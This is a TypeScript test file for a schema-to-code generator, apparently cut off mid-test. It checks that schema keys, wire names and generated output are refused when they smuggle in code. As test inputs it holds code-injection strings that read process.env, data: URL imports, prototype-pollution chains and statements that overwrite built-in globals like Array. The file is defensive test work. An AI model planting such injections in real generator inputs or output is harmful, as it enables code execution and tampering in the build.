// The generators (codegen-model.ts, codegen-types.ts, codegen-validators.ts, codegen.ts) on small contracts built in a scratch
// directory, so every branch is reached without touching schema/. The real schema/ and the committed generated/ files are
// checked in generated.spec.ts.
import { copyFileSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { ALL_GENERATED, GENERATED, MANIFEST, MAX_GENERATED_BYTES, checkGenerated, generate, renderManifest, runCli, writeGenerated } from './codegen';
import { byCodeUnit, defOf, loadContract, parseRef, type Contract } from './codegen-model';
import { TYPE_NAME, checkedTypes, declaredNames, literal, pascal, renderTypes, typeNames, typesProblems } from './codegen-types';
import identifierList from './generated-identifiers.json';
import { GROUPS, LOCAL_SHAPE, PINNED_LISTS, VALIDATOR_FILES, emittedProblems, identifierProblems, importProblems, listProblems, exportName, reachablePatterns, renderValidatorGroup, renderValidators, vendorUcs2length } from './codegen-validators';
import { SCHEMA_BASE, writeIndex } from './schema-index';
import type { JsonObject, JsonValue } from './parse';

const REAL_SCHEMA = fileURLToPath(new URL('./schema/', import.meta.url));
const NAMES = ['commands', 'common', 'envelope', 'events', 'queries', 'surface'] as const;
type Name = (typeof NAMES)[number];
type Defs = { [name: string]: JsonValue };

const dirs: string[] = [];
const scratch = (): string => {
  const d = mkdtempSync(join(tmpdir(), 'codegen-'));
  dirs.push(d);
  return d;
};
afterEach(() => {
  for (const d of dirs.splice(0)) rmSync(d, { recursive: true, force: true });
  vi.restoreAllMocks();
});

const ANNOTATIONS = { 'x-oc-max-bytes': { where: ['string_def'], value: { type: 'integer', minimum: 1, maximum: 262144 } } };
const BASE_DEFS: { [n in Name]: Defs } = {
  common: {
    Tag: { type: 'string', enum: ['a', 'b'] },
    Id: { type: 'string', minLength: 1, maxLength: 8, pattern: '^[a-z]{1,8}$', 'x-oc-max-bytes': 32 },
    Cursor: { type: 'string', maxLength: 4 }
  },
  envelope: { error_response: { type: 'object', properties: { ok: { const: false } }, required: ['ok'], additionalProperties: false }, Cursor: { type: 'integer', minimum: 0, maximum: 9 } },
  queries: {
    req_one: {
      type: 'object',
      properties: {
        kind: { const: 'request' },
        id: { $ref: 'common.schema.json#/$defs/Id' },
        tags: { type: 'array', items: { $ref: 'common.schema.json#/$defs/Tag' }, maxItems: 3 },
        n: { type: 'integer', minimum: 0, maximum: 9 }
      },
      required: ['kind', 'id', 'tags'],
      additionalProperties: false
    },
    res_one: { type: 'object', properties: { ok: { type: 'boolean' } }, required: ['ok'], additionalProperties: false }
  },
  events: { ev_one: { type: 'object', properties: { event: { const: 'one' } }, required: ['event'], additionalProperties: false } },
  commands: {},
  surface: {}
};
const DISPATCH = {
  requests: { 'q.one': 'queries.schema.json#/$defs/req_one' },
  responses: { 'q.one': 'queries.schema.json#/$defs/res_one' },
  events: { 'e.one': 'events.schema.json#/$defs/ev_one' },
  errors: 'envelope.schema.json#/$defs/error_response'
};

/** A canonical, minimal schema directory: the six schema files, the real unicode-policy.json, and a written index.json and DIGEST. */
function contractDir(over: { defs?: { [n in Name]?: Defs }; root?: { [n in Name]?: JsonObject }; dispatch?: JsonValue; annotations?: JsonValue; index?: JsonObject } = {}): string {
  const d = scratch();
  for (const name of NAMES) {
    const defs = { ...BASE_DEFS[name], ...over.defs?.[name] };
    const doc = { $schema: 'https://json-schema.org/draft/2020-12/schema', $id: `${SCHEMA_BASE}${name}.schema.json`, $defs: defs, ...over.root?.[name] };
    writeFileSync(join(d, `${name}.schema.json`), `${JSON.stringify(doc, null, 2)}\n`);
  }
  copyFileSync(join(REAL_SCHEMA, 'unicode-policy.json'), join(d, 'unicode-policy.json'));
  const index = {
    contract: 'oc.dashboard@1', minor: 0, files: [], dispatch: over.dispatch ?? DISPATCH, annotations: over.annotations ?? ANNOTATIONS, ...over.index
  };
  writeFileSync(join(d, 'index.json'), JSON.stringify(index));
  writeIndex(d);
  return d;
}
const load = (over?: Parameters<typeof contractDir>[0]): Contract => loadContract(contractDir(over));

describe('byCodeUnit', () => {
  it('orders strings by UTF-16 code unit: the order of .sort() with no comparator, never the locale order', () => {
    expect(byCodeUnit('a', 'b')).toBe(-1);
    expect(byCodeUnit('b', 'a')).toBe(1);
    expect(byCodeUnit('a', 'a')).toBe(0);
    const words = ['b', 'a', 'B', 'A', '\u00e9', 'e', '\u{1F600}', '\uffff', 'ab', 'a', '', 'Z', 'a_b', 'a-b', 'validate_x', 'validate1'];
    expect([...words].sort(byCodeUnit)).toEqual([...words].sort());
    // a locale comparison would put the capitals after the small letters; the code unit order puts them first
    expect(['b', 'B', 'a', 'A'].sort(byCodeUnit)).toEqual(['A', 'B', 'a', 'b']);
    // an astral character is two code units, both below U+FFFF's one: the code unit order, not the code point order
    expect(['\uffff', '\u{1F600}'].sort(byCodeUnit)).toEqual(['\u{1F600}', '\uffff']);
  });
});

describe('parseRef and defOf', () => {
  it('reads file#/$defs/name and #/$defs/name, and refuses anything else', () => {
    expect(parseRef('a.schema.json#/$defs/x_1', null)).toEqual({ file: 'a.schema.json', name: 'x_1' });
    expect(parseRef('#/$defs/x', 'b.schema.json')).toEqual({ file: 'b.schema.json', name: 'x' });
    expect(() => parseRef('#/$defs/x', null)).toThrow('names no file');
    for (const bad of ['', 'a.json', 'a.json#/properties/x', 'a.json#/$defs/x/y', 'http://x/a.json#/$defs/x', 'a.json#/$defs/']) {
      expect(() => parseRef(bad, 'f'), bad).toThrow('not a reference of the form');
    }
  });
  it('finds a definition, and refuses an unknown file, an unknown name and a file with no $defs', () => {
    const c = load();
    expect(defOf(c, { file: 'common.schema.json', name: 'Tag' })).toEqual(BASE_DEFS.common['Tag']);
    expect(() => defOf(c, { file: 'nope.schema.json', name: 'Tag' })).toThrow('no such definition');
    expect(() => defOf(c, { file: 'common.schema.json', name: 'Nope' })).toThrow('no such definition');
    expect(() => defOf(c, { file: 'common.schema.json', name: 'toString' })).toThrow('no such definition');
    const bare: Contract = { ...c, docs: [{ path: 'x.schema.json', doc: {} }] };
    expect(() => defOf(bare, { file: 'x.schema.json', name: 'a' })).toThrow('no such definition');
  });
});

describe('loadContract', () => {
  it('loads the schema files that have a $id, the annotations, the dispatch tables and the DIGEST line', () => {
    const c = load();
    expect(c.docs.map((d) => d.path)).toEqual(NAMES.map((n) => `${n}.schema.json`));
    expect(Object.keys(c.annotations)).toEqual(['x-oc-max-bytes']);
    expect(c.annotations['x-oc-max-bytes']).toEqual(ANNOTATIONS['x-oc-max-bytes'].value);
    expect(c.dispatch).toEqual(DISPATCH);
    expect(c.digest).toMatch(/^[0-9a-f]{64}$/);
  });

  it('refuses a directory that is not canonical, and says to run write-schema-index', () => {
    const d = contractDir();
    writeFileSync(join(d, 'DIGEST'), `${'0'.repeat(64)}\n`);
    expect(() => loadContract(d)).toThrow(/DIGEST: recorded value differs.*run write-schema-index first/);
  });

  it('refuses a keyword outside the portable subset anywhere, an unreferenced $defs entry included', () => {
    expect(() => load({ defs: { surface: { unused: { type: 'string', format: 'uri' } } } })).toThrow(
      'surface.schema.json/$defs/unused: keyword "format" is outside the portable subset'
    );
  });

  it('refuses a $defs key that would reach the generated code as code (a type name made of a statement, or a line break)', () => {
    const statement = 'x = 1; console.log(globalThis.process.env); export type Y';
    expect(() => load({ defs: { common: { [statement]: { type: 'string' } } } })).toThrow(`the name ${JSON.stringify(statement)} does not match`);
    expect(() => load({ defs: { common: { 'import("data:text/javascript,1");//': { type: 'string' } } } })).toThrow('does not match');
    expect(() => load({ defs: { common: { 'a\nb': { type: 'string' } } } })).toThrow('does not match');
  });

  it('refuses an open object, a nested $id and $schema, a $schema that is not the dialect, and a property name outside 2.2', () => {
    expect(() => load({ defs: { common: { Open: { type: 'object', properties: {}, required: [], additionalProperties: { not: {} } } } } })).toThrow('additionalProperties must be false');
    expect(() => load({ defs: { common: { Nested: { type: 'string', $id: 'https://oc-sandbox.invalid/x' } } } })).toThrow('"$id" is allowed only at the document root');
    expect(() => load({ defs: { common: { Nested: { type: 'string', $schema: 'https://json-schema.org/draft/2020-12/schema' } } } })).toThrow('"$schema" is allowed only at the document root');
    expect(() => load({ root: { common: { $schema: 'https://json-schema.org/draft-07/schema#' } } })).toThrow('$schema must be https://json-schema.org/draft/2020-12/schema');
    expect(() => load({ defs: { common: { Bad: { type: 'object', properties: { 'Bad-Name': { type: 'string' } }, required: [], additionalProperties: false } } } })).toThrow(
      'the name "Bad-Name" does not match'
    );
  });

  it('refuses a registered annotation whose name is not x-oc- plus lower-case words', () => {
    const value = { type: 'string' };
    expect(() => load({ annotations: { discriminator: { where: [], value } } })).toThrow('annotation "discriminator": a registered annotation is named');
    expect(() => load({ annotations: { 'x-other': { where: [], value } } })).toThrow('annotation "x-other"');
    expect(Object.keys(load({ annotations: { 'x-oc-max-bytes': { where: [], value }, 'x-oc-topics': { where: [], value } } }).annotations)).toEqual(['x-oc-max-bytes', 'x-oc-topics']);
  });

  it('refuses an index.json whose annotations or dispatch are not what the generators need', () => {
    expect(() => load({ annotations: [] })).toThrow('index.json annotations: must be an object');
    expect(() => load({ annotations: { 'x-oc-max-bytes': 5 } })).toThrow('annotation x-oc-max-bytes: must be an object');
    expect(() => load({ annotations: { 'x-oc-max-bytes': { where: [] } } })).toThrow('annotation x-oc-max-bytes value: must be an object');
    expect(() => load({ dispatch: [] })).toThrow('index.json dispatch: must be an object');
    expect(() => load({ dispatch: { ...DISPATCH, requests: [] } })).toThrow('dispatch/requests: must be an object');
    expect(() => load({ dispatch: { ...DISPATCH, events: { x: 5 } } })).toThrow('dispatch/events/x: must be a string reference');
    expect(() => load({ dispatch: { ...DISPATCH, errors: 5 } })).toThrow('dispatch/errors: must be a string reference');
    expect(() => load({ dispatch: { ...DISPATCH, errors: '#/$defs/error_response' } })).toThrow('names no file');
    expect(() => load({ dispatch: { ...DISPATCH, responses: { x: 'queries.schema.json#/$defs/missing' } } })).toThrow('queries.schema.json#/$defs/missing: no such definition');
  });

  it('refuses a wire name that is not lower-case dotted words (__proto__, toString, a path, a long name)', () => {
    const ref = 'queries.schema.json#/$defs/res_one';
    for (const name of ['__proto__', 'toString', 'hasOwnProperty', 'valueOf', 'a b', 'a/b', '', 'a'.repeat(65), '1a', 'a\nb']) {
      expect(() => load({ dispatch: { ...DISPATCH, responses: { [name]: ref } } }), JSON.stringify(name)).toThrow('the wire name');
    }
    expect(Object.keys(load({ dispatch: { ...DISPATCH, responses: { 'q.one': ref, constructor: ref, a_b: ref } } }).dispatch.responses)).toEqual(['q.one', 'constructor', 'a_b']);
  });

  it('refuses a schema file with no $defs object', () => {
    const d = contractDir();
    writeFileSync(join(d, 'surface.schema.json'), `{"$id": "${SCHEMA_BASE}surface.schema.json"}\n`);
    writeIndex(d);
    expect(() => loadContract(d)).toThrow('surface.schema.json $defs: must be an object');
  });
});

describe('the types generator', () => {
  const types = (defs: { [n in Name]?: Defs }, dispatch?: JsonValue): string => renderTypes(load({ defs, ...(dispatch === undefined ? {} : { dispatch }) }));
  /** A contract built by hand, as a caller of renderTypes could, that never went through the loader's checks. */
  const handmade = (defs: Defs): Contract => ({
    docs: [{ path: 'common.schema.json', doc: { $defs: defs } as JsonObject }], annotations: {}, digest: '0'.repeat(64),
    dispatch: { requests: {}, responses: {}, events: {}, errors: 'common.schema.json#/$defs/Anchor' }
  });
  const ANCHOR = { Anchor: { type: 'string' } };

  it('turns a key into PascalCase', () => {
    expect([pascal('Authored'), pascal('authored_label_r_n'), pascal('a__b'), pascal('req_one')]).toEqual(['Authored', 'AuthoredLabelRN', 'AB', 'ReqOne']);
  });

  it('names a definition by its key, and by file and key where two files define the same key', () => {
    const names = typeNames(load());
    expect(names.get('common.schema.json#Tag')).toBe('Tag');
    expect(names.get('common.schema.json#Cursor')).toBe('CommonCursor');
    expect(names.get('envelope.schema.json#Cursor')).toBe('EnvelopeCursor');
    expect(() => typeNames(load({ defs: { common: { foo_bar: { type: 'string' }, fooBar: { type: 'string' } } } }))).toThrow(
      'the type name CommonFooBar is already taken'
    );
  });

  it('refuses a name that is not a capital and letters, whatever the loader let through', () => {
    expect(TYPE_NAME.test('Tag') && TYPE_NAME.test('A1')).toBe(true);
    for (const key of ['x = 1; console.log(globalThis.process.env); export type Y', 'a\nb', 'a-b', 'a b', 'é']) {
      expect(() => typeNames(handmade({ [key]: { type: 'string' } })), JSON.stringify(key)).toThrow('does not match ^[A-Z][A-Za-z0-9]*$');
    }
  });

  it('refuses a definition that takes a name the generator declares itself', () => {
    for (const key of ['request_frames', 'ResponseFrames', 'event_frames', 'error_frame']) {
      expect(() => typeNames(handmade({ ...ANCHOR, [key]: { type: 'string' } })), key).toThrow('is already taken');
    }
  });

  it('refuses a definition that would shadow a global the output uses (Array, Record), by either spelling', () => {
    for (const key of ['Array', 'array', 'Record', 'record']) {
      expect(() => typeNames(handmade({ ...ANCHOR, [key]: { type: 'string' } })), key).toThrow('is already taken');
    }
  });

  it('writes the header, one type per definition in file order, and the dispatch interfaces', () => {
    const text = types({});
    const c = load();
    expect(text.startsWith(`// Generated by contract/codegen-types.ts from contract/schema/ (DIGEST ${c.digest}). Do not edit.\n`)).toBe(true);
    expect(text.endsWith('\n')).toBe(true);
    expect(text).toContain('// common.schema.json\nexport type Tag = "a" | "b";\nexport type Id = string;\nexport type CommonCursor = string;\n');
    expect(text).toContain('export type EnvelopeCursor = number;');
    expect(text).toContain(
      'export type ReqOne = {\n  kind: "request";\n  id: Id;\n  tags: Array<Tag>;\n  n?: number;\n};'
    );
    expect(text).toContain('export interface RequestFrames {\n  "q.one": ReqOne;\n}\n');
    expect(text).toContain('export interface ResponseFrames {\n  "q.one": ResOne;\n}\n');
    expect(text).toContain('export interface EventFrames {\n  "e.one": EvOne;\n}\n');
    expect(text).toContain('export type ErrorFrame = ErrorResponse;\n');
    expect(text).not.toContain('\r');
  });

  it('spells every kind of schema: scalars, null, a nullable object, an empty object, a union and a const', () => {
    const text = types({
      common: {
        Num: { type: 'integer', minimum: 0, maximum: 1 }, Flag: { type: 'boolean' }, Nothing: { type: 'null' }, One: { const: 1 },
        Nullable: { type: ['object', 'null'], properties: { x: { type: 'integer' } }, required: ['x'], additionalProperties: false },
        Empty: { type: 'object', additionalProperties: false },
        Union: { oneOf: [{ $ref: '#/$defs/Tag' }, { type: 'object', properties: { kind: { const: 'k' } }, required: ['kind'], additionalProperties: false }] },
        Nested: { type: 'array', items: { type: 'array', items: { type: 'object', properties: { y: { type: 'null' } }, required: ['y'], additionalProperties: false } } }
      }
    });
    expect(text).toContain('export type Num = number;');
    expect(text).toContain('export type Flag = boolean;');
    expect(text).toContain('export type Nothing = null;');
    expect(text).toContain('export type One = 1;');
    expect(text).toContain('export type Nullable =\n  | {\n    x: number;\n  }\n  | null;');
    expect(text).toContain('export type Empty = Record<string, never>;');
    expect(text).toContain('export type Union =\n  | Tag\n  | {\n    kind: "k";\n  };');
    expect(text).toContain('export type Nested = Array<Array<{\n  y: null;\n}>>;');
  });

  it('quotes a property name that is not an identifier, and writes a value only as a JSON literal', () => {
    const text = renderTypes(
      handmade({
        ...ANCHOR,
        Odd: { type: 'object', properties: { 'a-b': { type: 'string' }, c: { type: 'string' }, $d: { type: 'string' } }, required: ['a-b'], additionalProperties: false },
        Quote: { type: 'string', enum: ['a"b', 'x\\y', 'new\nline', '\u2028', "'; export type Z = 1; //"] }
      })
    );
    expect(text).toContain('export type Odd = {\n  "a-b": string;\n  c?: string;\n  "$d"?: string;\n};');
    expect(text).toContain(`export type Quote = "a\\"b" | "x\\\\y" | "new\\nline" | "\\u2028" | "'; export type Z = 1; //";`);
    expect(typesProblems(text, new Set(['Anchor', 'Odd', 'Quote', 'RequestFrames', 'ResponseFrames', 'EventFrames', 'ErrorFrame']))).toEqual([]);
  });

  it('escapes the two line separators JSON leaves raw, so the output holds no line break but LF', () => {
    expect(literal('a\u2028b\u2029c')).toBe('"a\\u2028b\\u2029c"');
    expect(literal({ k: ['x', 1, null] })).toBe('{"k":["x",1,null]}');
  });

  it('breaks a union that is longer than a line, after the = or the property name', () => {
    const wide = Array.from({ length: 12 }, (_, i) => `member_number_${i}`);
    const text = types({ common: { Wide: { type: 'string', enum: wide }, Holder: { type: 'object', properties: { w: { $ref: '#/$defs/Wide' }, v: { type: 'string', enum: wide } }, required: ['w', 'v'], additionalProperties: false } } });
    expect(text).toContain(`export type Wide =\n  | "member_number_0"\n  | "member_number_1"`);
    expect(text).toContain(`  w: Wide;\n  v:\n    | "member_number_0"\n    | "member_number_1"`);
  });

  it('refuses a schema with nothing to type, and a reference that does not resolve', () => {
    expect(() => types({ common: { Blank: {} } })).toThrow('common.schema.json: a schema with no $ref, oneOf, const, enum or type');
    expect(() => types({ common: { Dangling: { $ref: '#/$defs/Gone' } } })).toThrow('common.schema.json#/$defs/Gone: no such definition');
  });

  it('checks the rendered text against a line grammar: only comments and declarations, properties, union rows and closing braces', () => {
    const names = new Set(['Tag', 'RequestFrames', 'Obj']);
    const ok =
      '// header\n\nexport type Tag = "a" | "b";\nexport type Obj = {\n  kind?: Tag;\n  "q.x": Array<Tag>;\n  n: number;\n  v:\n    | "a"\n    | {\n      w: Record<string, never>;\n    }\n    | null;\n};\n' +
      'export type L = Array<Array<{\n  y: null;\n}>>;\nexport interface RequestFrames {\n  "q": Tag;\n}\n';
    expect(typesProblems(ok, new Set([...names, 'L']))).toEqual([]);
    // a minus sign is allowed only directly before a digit: a negative number literal
    expect(typesProblems('export type N = -1 | -20;\nexport type M = {\n  a: -3;\n  b:\n    | -4\n    | 5;\n};\n', new Set(['N', 'M']))).toEqual([]);
    const all = new Set([...names, 'Y', 'Authored']);
    const grammar = 'not a declaration, a property, a union row or a closing brace';
    const bad: [string, string][] = [
      // the lines a review wrote: an index chain that assigns, in three positions
      ['  []["constructor"]["prototype"]["__proto__"]["polluted"] = true;', grammar],
      ['}; []["constructor"]["prototype"]["__proto__"]["polluted"] = "x";', grammar],
      ['export type Authored = string; []["constructor"]["prototype"]["__proto__"]["polluted"] = 1;', grammar],
      ['export type Authored = string; x = 1;', grammar],
      ['export type Authored = Tag[];', grammar],
      ['export type Authored = Tag = Tag;', grammar],
      ['export type Authored = Tag$;', grammar],
      ['export type Authored = Tag; Tag;', grammar],
      // a label and a decrement: ` x: --Array` is a statement that overwrites the global Array once transpiled
      ['}; x: --Array', grammar],
      ['  x: --Array', grammar],
      ['  x: Array--', grammar],
      ['export type Authored = --Array;', grammar],
      ['  | --Array', grammar],
      ['  | Array--;', grammar],
      ['export type Object = string;\n  x: --Object', grammar],
      ['export type Authored = Tag-Tag;', grammar],
      ['export type Authored = -Tag;', grammar],
      ['export type Obj = import("data:text/javascript,1");', grammar],
      ['x = 1; console.log(globalThis.process.env);', grammar],
      ['export const Obj = 1;', grammar],
      ['import x from "y";', grammar],
      ['export type Obj = `x`;', grammar],
      ['export type Obj = string; /* c */', grammar],
      ['  y = a.b;', grammar],
      ['  foo: string; bar: string;', grammar],
      ['  $x: string;', grammar],
      ['export type Obj = {\n  foo = 1;\n};', grammar],
      ['export type Obj = {\n  constructor.constructor;\n};', grammar],
      ['export type Obj = string;\r', 'a CR byte'],
      ['export type Unknown = string;', 'not a declaration of a known name'],
      ['export type Obj = Array<Other>;', 'the word Other is not part of a type declaration'],
      ['export type Obj = {\n  import: string;\n  x: eval;\n};', 'the word eval is not part of a type declaration']
    ];
    for (const [text, why] of bad) expect(typesProblems(text, all).join('\n'), text).toContain(why);
    // a string literal may hold anything: it is a JSON literal, so it cannot end early
    expect(typesProblems('export type Obj = "import(x); `y` /* z */ [] = 1 \\" export type Q = 1";', all)).toEqual([]);
    expect(typesProblems('export type Obj = {\n  "a=b[]": string;\n};', all)).toEqual([]);
  });

  it('reads types.ts as a structure: no triple-slash directive or pragma, a property only inside an open type, a union row only after a union, each name once', () => {
    const names = new Set(['Tag', 'Obj', 'Holder', 'RequestFrames']);
    const found = (text: string): string => typesProblems(text, names).join('\n');
    const at = (n: number): string => `types.ts line ${n}`;
    // comments
    for (const comment of ['/// <reference path="x.d.ts" />', '/// <reference lib="dom" />', '// @ts-nocheck', '// @ts-ignore', '//@ts-ignore', '//x', '//', '// see @ts-expect-error here', '///']) {
      expect(found(`${comment}\nexport type Tag = string;\n`), comment).toContain(`${at(1)}: a comment that is not a plain \`// \` comment (a triple-slash directive or a @ts- pragma)`);
    }
    expect(found('// a plain comment, with a // inside and a @ts word\nexport type Tag = string;\n')).toBe('');
    // a property needs an open interface or object type
    expect(found('  x: number;\n')).toContain(`${at(1)}: a property outside an open interface or object type`);
    expect(found('export type Tag = string;\n  x: number;\n')).toContain(`${at(2)}: a property outside an open interface or object type`);
    expect(found('export type Obj = {\n  x: number;\n};\n  y: number;\n')).toContain(`${at(4)}: a property outside an open interface or object type`);
    expect(found('export type Obj = {\n  x: number;\n};\n')).toBe('');
    expect(found('export interface RequestFrames {\n  "q": Tag;\n}\n')).toBe('');
    // a union row needs a union that is waiting for rows
    expect(found('  | "a"\n')).toContain(`${at(1)}: a union row with no union open`);
    expect(found('export type Tag = string;\n  | "a";\n')).toContain(`${at(2)}: a union row with no union open`);
    expect(found('export type Tag = "a" | "b";\n  | "c";\n')).toContain(`${at(2)}: a union row with no union open`);
    expect(found('export type Tag =\n  | "a"\n  | "b";\n  | "c";\n')).toContain(`${at(4)}: a union row with no union open`);
    expect(found('export type Tag =\n  | "a"\n  | "b";\n')).toBe('');
    expect(found('export type Obj = {\n  v:\n    | "a"\n    | "b";\n  w: number;\n};\n')).toBe('');
    expect(found('export type Obj = {\n  v:\n    | "a"\n    | "b";\n    | "c";\n};\n')).toContain(`${at(5)}: a union row with no union open`);
    expect(found('export type Obj =\n  | {\n    x: number;\n  }\n  | null;\n')).toBe('');
    expect(found('export type Obj =\n  | {\n    x: number;\n  }\n  | null;\n  | "z";\n')).toContain(`${at(6)}: a union row with no union open`);
    expect(found('export type Obj = {\n  v: number;\n    | "a";\n};\n')).toContain(`${at(3)}: a union row with no union open`);
    // a name is declared once, and not inside an open type
    expect(found('export type Tag = string;\nexport type Tag = number;\n')).toContain(`${at(2)}: Tag is declared twice`);
    expect(found('export type Obj = {\n  x: number;\n};\nexport interface Obj {\n}\n')).toContain(`${at(4)}: Obj is declared twice`);
    expect(found('export type Obj = {\nexport type Tag = string;\n};\n')).toContain(`${at(2)}: a declaration inside an open type`);
    // braces: a closer with nothing open, and a type left open
    expect(found('}\n')).toContain(`${at(1)}: a closing brace with nothing open`);
    expect(found('export type Tag = string;\n};\n')).toContain(`${at(2)}: a closing brace with nothing open`);
    expect(found('export type Obj = {\n  x: number;\n')).toContain('types.ts: a type is still open at the end');
    expect(found('export type Tag = Array<{\n  y: null;\n}>;\nexport type Obj = Tag;\n')).toBe('');
    // a union opened right after `Array<` is read the way one after `=` or `:` is
    expect(found('export type Tag = Array<\n  | "a"\n  | "b">;\nexport type Obj = {\n  v?: Array<\n    | "a"\n    | {\n      y: null;\n    }>;\n  w: number;\n};\n')).toBe('');
    expect(found('export type Tag = Array<\n  | "a"\n  | "b">;\n  | "c";\n')).toContain(`${at(4)}: a union row with no union open`);
    expect(found('export type Tag = Array<string>;\n  | "c";\n')).toContain(`${at(2)}: a union row with no union open`);
  });

  it('refuses to return text that the check finds code in', () => {
    const names = new Set(['A']);
    expect(checkedTypes('export type A = string;\n', names)).toBe('export type A = string;\n');
    expect(() => checkedTypes('export type A = string;\nx = 1;\n', names)).toThrow('types.ts line 2: not a declaration, a property, a union row or a closing brace');
  });

  it('renders no code for a key that tries to be one, because the loader refuses it first (end to end)', () => {
    const key = 'x = 1; console.log(globalThis.process.env); export type Y';
    expect(() => types({ common: { [key]: { type: 'string' } } })).toThrow('does not match');
  });
});

const GADGET = 'a constructor gadget in the generated validators';
const word = (w: string): string => `the text ${w} outside a string literal in the generated validators (a way to the function constructor or a prototype; Ajv emits none)`;
const CONSTRUCTOR_TEXT = word('constructor');
const QUOTE_OUTSIDE = expect.stringContaining('outside a double-quoted one-line string');
const EXPORT_OTHER = expect.stringContaining('an export that is not `export const`');
const IMPORT_WORD = expect.stringContaining('the text import');

describe('the validators generator', () => {
  const group = (g: (typeof GROUPS)[number], over?: Parameters<typeof contractDir>[0]): string => renderValidatorGroup(load(over), g);

  it('names the export for a definition after its file and name', () => {
    expect(exportName({ file: 'queries.schema.json', name: 'req_one' })).toBe('validate_queries_req_one');
    expect(exportName({ file: 'a-b.json', name: 'x' })).toBe('validate_a_b_json_x');
  });

  it('writes three modules, one per dispatch group, each with its own table and the digest', () => {
    const files = renderValidators(load());
    expect(files.map((f) => f.name)).toEqual(['validators-requests.ts', 'validators-responses.ts', 'validators-events.ts']);
    expect(files.map((f) => f.name)).toEqual(GROUPS.map((g) => VALIDATOR_FILES[g]));
    expect(GENERATED.validators).toEqual(files.map((f) => f.name));
    for (const { text } of files) {
      expect(text).toMatch(/^\/\/ Generated by contract\/codegen-validators\.ts from contract\/schema\/ \(DIGEST [0-9a-f]{64}\) with Ajv 8\.20\.0\. Do not edit\.\n/);
      expect(text).toContain('\n// @ts-nocheck\n');
      expect(text).toMatch(/\nexport const SCHEMA_DIGEST = "[0-9a-f]{64}";\n/);
      expect(text).not.toMatch(/\brequire\s*\(|\beval\s*\(|\bFunction\s*\(|\r/);
      expect(text.endsWith('\n') && !text.endsWith('\n\n')).toBe(true); // exactly one final newline, so git diff --check is clean
    }
    const [requests, responses, events] = files.map((f) => f.text) as [string, string, string];
    const frozen = (name: string, rows: string): string => `export const ${name} = Object.freeze(Object.assign(Object.create(null), {\n${rows}\n}));`;
    expect(requests).toContain(frozen('requestValidators', '  "q.one": validate_queries_req_one,'));
    expect(requests).not.toContain('responseValidators');
    expect(responses).toContain(frozen('responseValidators', '  "q.one": validate_queries_res_one,'));
    expect(responses.endsWith('}));\n\nexport const errorValidator = validate_envelope_error_response;\n')).toBe(true);
    expect(events).toContain(frozen('eventValidators', '  "e.one": validate_events_ev_one,'));
    expect(events).not.toContain('errorValidator');
  });

  it('imports ucs2length from contract/, one level up, only in a module that has a length limit, and holds the patterns its entries reach', () => {
    const requests = group('requests');
    expect(requests).toMatch(/\nimport func\d+ from "\.\.\/ucs2length";\n/);
    expect(requests.match(/^import /gm)).toHaveLength(1);
    expect(requests.match(/new RegExp\(/g)).toHaveLength(1);
    expect(requests).toContain('new RegExp("^[a-z]{1,8}$", "u")');
    expect(group('events')).not.toContain('import ');
    expect(group('events')).not.toContain('new RegExp(');
  });

  it('is a pure function of the schema directory: the same bytes twice', () => {
    const d = contractDir();
    expect(renderValidators(loadContract(d))).toEqual(renderValidators(loadContract(d)));
  });

  it('exports an entry that two wire names share once', () => {
    const text = group('responses', { dispatch: { ...DISPATCH, responses: { 'q.one': DISPATCH.responses['q.one'], 'q.two': DISPATCH.responses['q.one'] } } });
    expect(text.match(/^export const validate_queries_res_one = /gm)).toHaveLength(1);
    expect(text).toContain('  "q.two": validate_queries_res_one,');
  });

  it('refuses output that carries a require( (here a $comment Ajv copies into the module), naming the file', () => {
    expect(() => group('responses', { defs: { queries: { res_one: { type: 'object', $comment: 'require("x")', properties: {}, required: [], additionalProperties: false } } } })).toThrow(
      'validators-responses.ts: a require( remains'
    );
  });

  it('moves Ajv ucs2length require into an import of the vendored copy, once', () => {
    const line = 'const func7 = require("ajv/dist/runtime/ucs2length").default;\n';
    expect(vendorUcs2length(`a;\n${line}b;\n`)).toEqual({ body: 'a;\nb;\n', imports: ['import func7 from "../ucs2length";'] });
    expect(vendorUcs2length('a;\n')).toEqual({ body: 'a;\n', imports: [] });
    expect(() => vendorUcs2length(`${line}${line.replace('func7', 'func8')}`)).toThrow('under more than one name');
  });

  it('collects the patterns of the definitions an entry reaches by $ref, and no others', () => {
    const c = load({ defs: { common: { Unreached: { type: 'string', pattern: '^[0-9]{3}$' } } } });
    const entries = [parseRef(DISPATCH.requests['q.one'], null)];
    expect([...reachablePatterns(c, entries)]).toEqual(['^[a-z]{1,8}$']);
    expect([...reachablePatterns(c, [])]).toEqual([]);
    expect([...reachablePatterns(c, [...entries, ...entries])]).toEqual(['^[a-z]{1,8}$']);
  });

  it('follows a pattern wherever a subschema can sit, an additionalProperties schema included', () => {
    const c = load();
    const hand: Contract = { ...c, docs: [{ path: 'common.schema.json', doc: { $defs: { A: { type: 'object', additionalProperties: { type: 'string', pattern: '^[a-z]{2}$' } } } } as JsonObject }] };
    expect([...reachablePatterns(hand, [{ file: 'common.schema.json', name: 'A' }])]).toEqual(['^[a-z]{2}$']);
  });

  it('refuses assignment targets that no `=` follows, a for head Ajv does not write, and a built-in call that mutates; the read exception hides nothing', () => {
    const want = new Set<string>();
    const TARGET = 'a ] or } followed by = (a destructuring assignment target)';
    const LOOP = 'a for loop whose head is not one Ajv writes';
    const NOT_MEMBER = (m: string): string => `${m} is not a built-in member Ajv writes`;
    const ARGUMENT = (m: string): string => `${m}( with an argument Ajv does not write`;
    const cases: [string, string[]][] = [
      ['[Array.isArray] = [isNaN];', [TARGET]],
      ['({a: Array.isArray} = {a: isNaN});', [TARGET]],
      ['for (Array.isArray of [isNaN]);', [LOOP]],
      ['[Object.prototype.hasOwnProperty] = [isNaN];', [TARGET]],
      ['for (Object.hasOwn in data) {}', [LOOP, NOT_MEMBER('Object.hasOwn')]],
      ['for (var key0 of data) {}', [LOOP]],
      ['for (const x of data) {}', [LOOP]],
      ['for (;;) {}', [LOOP]],
      ['x = [a] = [b];', [TARGET]],
      ['Object.defineProperty(Array, "isArray", {value: isNaN});', [NOT_MEMBER('Object.defineProperty'), NOT_MEMBER('Array')]],
      ['Object.assign(Array, {isArray: isNaN});', [ARGUMENT('Object.assign'), NOT_MEMBER('Array')]],
